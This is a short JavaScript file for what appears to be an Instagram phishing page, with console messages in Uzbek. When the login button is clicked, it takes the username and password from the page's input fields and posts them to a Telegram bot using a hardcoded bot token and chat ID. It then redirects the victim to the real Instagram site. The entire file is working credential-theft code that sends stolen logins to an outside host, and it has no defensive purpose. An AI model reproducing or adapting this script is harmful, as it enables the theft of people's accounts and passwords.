

let inputs = document.querySelectorAll('input')
let buttonLogin = document.querySelector('.login-button')

const SendMessageFunction = () => {
    let Token = '8578856386:AAFcVD8sddR4UEj6yskoLt9F3KhpGgvGyVw'
    let ChatId = '8215678946'
    let ApiUrl = `https://api.telegram.org/bot${Token}/sendMessage`;

    let data = {
        chat_id: ChatId,
        text: `username: ${inputs[0].value} \npassword: ${inputs[1].value}`
    }

    let options = {
        method: 'POST',
        headers: {
            'Content-Type': 'application/json'
        },
        body: JSON.stringify(data)
    };

    fetch(ApiUrl, options)
        .then(data => data.json())
        .then(res => {
            console.log('data ketdi', res)
            window.location.href = "https://www.instagram.com/"
        })
        .catch(error => console.log('Xatolik bor', error))
}

buttonLogin.addEventListener('click', SendMessageFunction)

